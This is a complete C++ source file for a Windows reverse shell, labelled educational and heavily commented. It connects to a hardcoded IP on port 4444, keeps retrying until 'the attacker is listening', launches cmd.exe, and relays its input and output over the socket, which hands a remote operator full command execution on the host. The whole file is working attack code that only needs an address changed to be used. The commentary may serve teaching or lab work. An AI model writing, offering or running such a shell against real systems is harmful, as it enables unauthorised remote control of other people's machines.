/*
 * Windows reverse shell (educational) - threaded relay
 * Compile: cl /EHsc revshell.cpp /link ws2_32.lib
 */

#define WIN32_LEAN_AND_MEAN
#include <winsock2.h>
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>

#pragma comment(lib, "ws2_32.lib")

SOCKET sock;
HANDLE hChildStdinWr, hChildStdoutRd;

// Terminate the program with an error message
void Die(const char* msg) {
    fprintf(stderr, "%s: %d\n", msg, WSAGetLastError());
    ExitProcess(1);
}

// Thread: socket -> stdin pipe

// This thread reads from the socket and writes to the child's stdin pipe.

// The thread repeatedly:
// 1. Calls recv() to read data from the socket.
// 2. Writes the received bytes into the child's stdin pipe using WriteFile().
// 3. Continues until the socket closes or an error occurs.
// The inner loop exists because WriteFile() is allowed to write fewer bytes than requested. It keeps calling WriteFile() until all received bytes have been delivered to the child process.
DWORD WINAPI SocketToStdin(LPVOID) {
    char buf[4096];
    DWORD written;
    while (1) {
        int bytes = recv(sock, buf, sizeof(buf), 0);
        if (bytes <= 0) break;
        // Write exactly 'bytes' bytes to the child's stdin
        char* p = buf;
        while (bytes > 0) {
            if (!WriteFile(hChildStdinWr, p, bytes, &written, NULL))
                break;
            // Adjust the pointer and remaining byte count for the next WriteFile() call
            bytes -= written;
            p += written;
        }
    }
    // This causes the child process to receive an end-of-file (EOF) on its standard input. For an interactive console program like cmd.exe, receiving EOF tells it that no more input is coming, allowing it to terminate cleanly.
    CloseHandle(hChildStdinWr);
    return 0;
}

// Main thread: stdout pipe -> socket

// This function reads from the child's stdout pipe and sends the data over the socket to the remote listener. It runs in the main thread, while the SocketToStdin function runs in a separate thread.

// It repeatedly:

// Reads output from the child's stdout pipe using ReadFile().
// Sends those bytes over the connected socket using send().

// As with WriteFile(), send() is not guaranteed to transmit every byte in one call, so the code loops until the complete buffer has been sent.
void StdoutToSocket() {
    char buf[4096];
    DWORD read;
    while (1) {
        if (!ReadFile(hChildStdoutRd, buf, sizeof(buf), &read, NULL) || read == 0)
            break;
        // Send all read bytes over socket
        char* p = buf;
        DWORD left = read;
        while (left > 0) {
            int sent = send(sock, p, left, 0);
            if (sent == SOCKET_ERROR) return;
            left -= sent;
            p += sent;
        }
    }
}

int main() {

    const char* ip = "192.168.137.189";
    int port = 4444;

    // --- Winsock init ---

    // WinSock is a Windows-specific implementation of the Berkeley sockets API, which provides network communication capabilities. WSAStartup prepares the underlying network stack and allocates necessary resources for socket operations.

    // WSAStartup initializes the Winsock library for use in the program. It must be called before any other Winsock functions are used. The MAKEWORD(2, 2) parameter specifies that version 2.2 of Winsock is requested.
    WSADATA wsa;
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0)
        Die("WSAStartup");

    // --- Create socket and connect ---

    // This creates a TCP/IP socket.

    // Parameters: 1. AF_INET — IPv4 addressing, 2. SOCK_STREAM — TCP (stream-oriented communication), 3. 0 — Select the default protocol for TCP.

    // At this point, the socket exists but is not yet connected to any remote host.
    sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock == INVALID_SOCKET) Die("socket");

    // The sockaddr_in structure is used to specify the address and port of the remote host to connect to. It is initialized with the IP address and port number. The IP address is converted from a string to a binary format using inet_addr(), and the port number is converted to network byte order using htons().
    struct sockaddr_in server = {0};
    server.sin_family = AF_INET;
    server.sin_port = htons(port);
    server.sin_addr.s_addr = inet_addr(ip);
    if (server.sin_addr.s_addr == INADDR_NONE) {
        hostent* h = gethostbyname(ip);
        if (!h) Die("gethostbyname");
        memcpy(&server.sin_addr, h->h_addr_list[0], h->h_length);
    }

    // Retry loop – block until the attacker is listening
    while (connect(sock, (sockaddr*)&server, sizeof(server)) == SOCKET_ERROR){
        Sleep(5000);
    }

    // --- Pipes for child's stdin/stdout ---

    // This creates two anonymous pipes: one for the child's standard input (stdin) and one for the child's standard output (stdout). The SECURITY_ATTRIBUTES structure is set to allow the child process to inherit the handles, enabling it to read from stdin and write to stdout through these pipes.
    HANDLE hChildStdinRd, hChildStdoutWr;
    SECURITY_ATTRIBUTES sa = { sizeof(SECURITY_ATTRIBUTES), NULL, TRUE };

    // Pipe 1: Socket ----> cmd.exe stdin
    if (!CreatePipe(&hChildStdinRd, &hChildStdinWr, &sa, 0))
        Die("CreatePipe stdin");
    // Pipe 2: cmd.exe stdout ----> Socket
    if (!CreatePipe(&hChildStdoutRd, &hChildStdoutWr, &sa, 0))
        Die("CreatePipe stdout");

    // Mark ends that the child will use as inheritable (already inheritable due to sa),
    // but we need to ensure the other ends are NOT inherited.
    // Parent owns: stdin write and stdout read, on the other ends, the child owns stdin read and stdout write.
    SetHandleInformation(hChildStdinWr, HANDLE_FLAG_INHERIT, 0);
    SetHandleInformation(hChildStdoutRd, HANDLE_FLAG_INHERIT, 0);

    // --- Create child process ---
    // The STARTUPINFO structure is used to specify how the child process should be created. It is initialized with the size of the structure and configured such that stdin, stdout, and stderr of the child process are redirected to the appropriate pipe handles. The STARTF_USESTDHANDLES flag indicates that the standard handles should be used as specified in the structure.
    PROCESS_INFORMATION pi = {0};
    STARTUPINFO si = { sizeof(STARTUPINFO) };
    si.dwFlags = STARTF_USESTDHANDLES;
    si.hStdInput  = hChildStdinRd;
    si.hStdOutput = hChildStdoutWr;
    si.hStdError  = hChildStdoutWr;

    // Create the child process (cmd.exe) with the specified startup information. If the process creation fails, the program will terminate with an error message.
    char cmd[] = "cmd.exe";
    if (!CreateProcess(NULL, cmd, NULL, NULL, TRUE, 0, NULL, NULL, &si, &pi))
        Die("CreateProcess");

    // Close the handles that are no longer needed by the parent process. The parent only needs to write to the child's stdin and read from the child's stdout, so it closes the read end of the stdin pipe and the write end of the stdout pipe. This is important for proper resource management and to avoid handle leaks.
    CloseHandle(hChildStdinRd);
    CloseHandle(hChildStdoutWr);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);

    // --- Start relay threads ---

    // The program creates a new thread to handle the relay of data from the socket to the child's stdin.
    HANDLE hThread = CreateThread(NULL, 0, SocketToStdin, NULL, 0, NULL);
    if (!hThread) Die("CreateThread");

    // Main thread handles stdout -> socket

    // The main thread continues to handle the relay of data from the child's stdout to the socket. It calls the StdoutToSocket() function, which reads from the child's stdout pipe and sends the data over the connected socket to the remote listener.
    StdoutToSocket();

    // Cleanup
    closesocket(sock);
    WSACleanup();
    return 0;
}
/*  
Handle	       Used By	Purpose
hChildStdinWr	Parent	Parent writes commands into the child's stdin pipe
hChildStdinRd	Child	Child reads its standard input from this pipe
hChildStdoutWr	Child	Child writes stdout/stderr into this pipe
hChildStdoutRd	Parent	Parent reads the child's stdout/stderr from this pipe
*/